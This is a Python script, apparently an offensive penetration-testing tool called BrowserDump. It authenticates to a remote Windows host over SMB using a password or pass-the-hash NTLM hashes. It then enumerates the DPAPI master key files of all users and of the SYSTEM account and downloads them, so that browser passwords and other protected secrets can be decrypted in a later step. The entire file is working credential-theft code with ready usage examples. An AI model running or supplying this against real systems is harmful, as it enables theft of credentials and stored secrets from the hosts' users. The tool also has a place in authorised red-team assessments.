#!/usr/bin/env python3
r"""
BrowserDump -- Download raw DPAPI master key files from a host via SMB (no dploot, no LSASS).

User + System (no flags -- downloads both):
  python3 mk_download.py 192.168.1.50 -d example.local -u admin -p 'Password123'

Pass-the-Hash (NT hash instead of password):
  python3 mk_download.py 192.168.1.50 -d example.local -u admin --hashes aad3b435b51404eeaad3b435b51404ee:<nthash>

User keys only:
  python3 mk_download.py 192.168.1.50 -d example.local -u admin -p 'Password123' --usermasterkeys

System keys only:
  python3 mk_download.py 192.168.1.50 -d example.local -u admin -p 'Password123' --systemkeys

Both explicitly:
  python3 mk_download.py 192.168.1.50 -d example.local -u admin -p 'Password123' --usermasterkeys --systemkeys

Specific user:
  python3 mk_download.py 192.168.1.50 -d example.local -u admin -p 'Password123' --target-user alice

Decryption (separate step):
  python3 mk_convert.py -e ./masterkeys_192.168.1.50 -p 'Password123'
  python3 mk_convert.py -e ./masterkeys_192.168.1.50 --dpapi-system 0x<hex>
"""

import argparse
import ntpath
import re
import sys
import time
from io import BytesIO
from pathlib import Path

try:
    from impacket.smbconnection import SMBConnection
except ImportError:
    print("[!] impacket required: pip install impacket", file=sys.stderr)
    sys.exit(1)

SHARE = "C$"
SKIP_USERS = {"All Users", "Default User", "Public", "desktop.ini", "Default"}
DOWNLOAD_RETRIES = 3
DOWNLOAD_RETRY_DELAY = 1
GUID_RE = re.compile(
    r"^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$",
    re.IGNORECASE,
)
SID_RE = re.compile(r"^S-1-5-\d[\d-]+$")

USER_PROTECT_PATH = r"AppData\Roaming\Microsoft\Protect"
SYSTEM_PROTECT_PATH = r"Windows\System32\Microsoft\Protect\S-1-5-18"


def establish_smb_connection(host, args):
    """Authenticate to the target host via SMB and return the connection object."""
    conn = SMBConnection(host, host, None)
    lmhash = ""
    nthash = ""
    if args.hashes:
        parts = args.hashes.split(":")
        lmhash = parts[0]
        nthash = parts[1] if len(parts) > 1 else ""
    conn.login(
        args.username or "",
        args.password or "",
        args.domain or "",
        lmhash=lmhash,
        nthash=nthash,
    )
    return conn


def list_dir(conn, path):
    """List directory entries on the remote share, excluding '.' and '..'."""
    path_norm = ntpath.normpath(path)
    if not path_norm.endswith("*"):
        path_norm = ntpath.join(path_norm, "*")
    try:
        entries = conn.listPath(SHARE, path_norm)
        return [e for e in entries if e.get_longname() not in (".", "..")]
    except Exception:
        return []


def download_file(conn, remote_path, local_path):
    """Download a single file from the remote share with retry logic for sharing violations."""
    data = []

    def cb(d):
        data.append(d)

    for attempt in range(1, DOWNLOAD_RETRIES + 1):
        try:
            data.clear()
            conn.getFile(SHARE, remote_path, cb)
            local_path.parent.mkdir(parents=True, exist_ok=True)
            local_path.write_bytes(b"".join(data))
            return True
        except Exception as e:
            err = str(e)
            if "STATUS_SHARING_VIOLATION" in err and attempt < DOWNLOAD_RETRIES:
                time.sleep(DOWNLOAD_RETRY_DELAY)
                continue
            return False
    return False


def enumerate_user_masterkeys(conn, host, target_user=None):
    """Find all user master key files via SMB under Users\\<name>\\AppData\\...\\Protect."""
    results = []
    users_entries = list_dir(conn, "Users")
    for entry in users_entries:
        if not entry.is_directory():
            continue
        username = entry.get_longname()
        if username in SKIP_USERS:
            continue
        if target_user and username.lower() != target_user.lower():
            continue

        protect_path = ntpath.join("Users", username, USER_PROTECT_PATH)
        sid_entries = list_dir(conn, protect_path)
        for sid_entry in sid_entries:
            if not sid_entry.is_directory():
                continue
            sid_name = sid_entry.get_longname()
            if not SID_RE.match(sid_name):
                continue

            sid_path = ntpath.join(protect_path, sid_name)
            mk_entries = list_dir(conn, sid_path)
            for mk_entry in mk_entries:
                fname = mk_entry.get_longname()
                if mk_entry.is_directory() or not GUID_RE.match(fname):
                    continue
                remote = ntpath.join(sid_path, fname)
                local_rel = Path("Users") / username / "AppData" / "Roaming" / "Microsoft" / "Protect" / sid_name / fname
                results.append((username, sid_name, fname, remote, local_rel))

    return results


def enumerate_system_masterkeys(conn, host):
    """Find all system master key files via SMB under Windows\\System32\\...\\Protect\\S-1-5-18."""
    results = []

    for sub in ("", "User"):
        base = ntpath.join(SYSTEM_PROTECT_PATH, sub) if sub else SYSTEM_PROTECT_PATH
        entries = list_dir(conn, base)
        for entry in entries:
            fname = entry.get_longname()
            if entry.is_directory() or not GUID_RE.match(fname):
                continue
            remote = ntpath.join(base, fname)
            if sub:
                local_rel = Path("Windows") / "System32" / "Microsoft" / "Protect" / "S-1-5-18" / sub / fname
            else:
                local_rel = Path("Windows") / "System32" / "Microsoft" / "Protect" / "S-1-5-18" / fname
            results.append(("SYSTEM", "S-1-5-18", fname, remote, local_rel))

    return results


def main():
    parser = argparse.ArgumentParser(
        description="Download raw DPAPI master key files from a host via SMB",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__,
    )
    parser.add_argument("host", help="Target host IP or hostname")
    parser.add_argument("-d", "--domain", default="", help="Domain name")
    parser.add_argument("-u", "--username", default="", help="Username")
    parser.add_argument("-p", "--password", default="", help="Password")
    parser.add_argument("--hashes", metavar="LMHASH:NTHASH",
                        help="NTLM hashes for pass-the-hash (format LMHASH:NTHASH)")
    parser.add_argument("-o", "--output", metavar="DIR",
                        help="Output directory (default: masterkeys_<HOST>)")

    parser.add_argument("--usermasterkeys", action="store_true",
                        help="Download user master keys")
    parser.add_argument("--systemkeys", action="store_true",
                        help="Download system master keys")

    parser.add_argument("--target-user", metavar="NAME",
                        help="Download master keys only for the specified user")

    args = parser.parse_args()

    output_dir = Path(args.output) if args.output else Path("masterkeys_%s" % args.host)

    print("[*] Connecting to %s ..." % args.host)
    try:
        conn = establish_smb_connection(args.host, args)
    except Exception as e:
        print("[!] Connection error: %s" % e, file=sys.stderr)
        sys.exit(1)
    print("[*] Authenticated as %s\\%s" % (args.domain or ".", args.username))
    print()

    download_user = args.usermasterkeys
    download_system = args.systemkeys
    if not download_user and not download_system:
        download_user = True
        download_system = True

    user_results = []
    system_results = []

    if download_user:
        print("[*] Searching for user master keys ...")
        user_results = enumerate_user_masterkeys(conn, args.host, args.target_user)
        users_found = {}
        for username, sid, guid, _, _ in user_results:
            if username not in users_found:
                users_found[username] = {"sid": sid, "count": 0}
            users_found[username]["count"] += 1

        if users_found:
            for uname in sorted(users_found):
                info = users_found[uname]
                print("    %-25s SID: %s  (%d keys)" % (uname, info["sid"], info["count"]))
        else:
            print("    None found")
        print()

    if download_system:
        print("[*] Searching for system master keys ...")
        system_results = enumerate_system_masterkeys(conn, args.host)
        if system_results:
            print("    S-1-5-18 (SYSTEM)  (%d keys)" % len(system_results))
        else:
            print("    None found")
        print()

    all_results = user_results + system_results
    if not all_results:
        print("[!] No master key files found")
        sys.exit(1)

    print("[*] Downloading to: %s" % output_dir)

    ok_count = 0
    fail_count = 0

    for owner, sid, guid, remote, local_rel in all_results:
        local_path = output_dir / local_rel

        success = download_file(conn, remote, local_path)
        if success:
            ok_count += 1
        else:
            fail_count += 1
            print("    [!] Failed: %s" % remote)

    conn.close()

    print()
    print("=" * 60)
    print("  Results:")
    print("=" * 60)

    if user_results:
        print("  User master keys:   %d files -> %s/Users/.../" % (
            len(user_results), output_dir))
    if system_results:
        print("  System master keys: %d files -> %s/Windows/.../" % (
            len(system_results), output_dir))

    print()
    print("  Downloaded: %d / %d" % (ok_count, ok_count + fail_count))

    print()


if __name__ == "__main__":
    main()
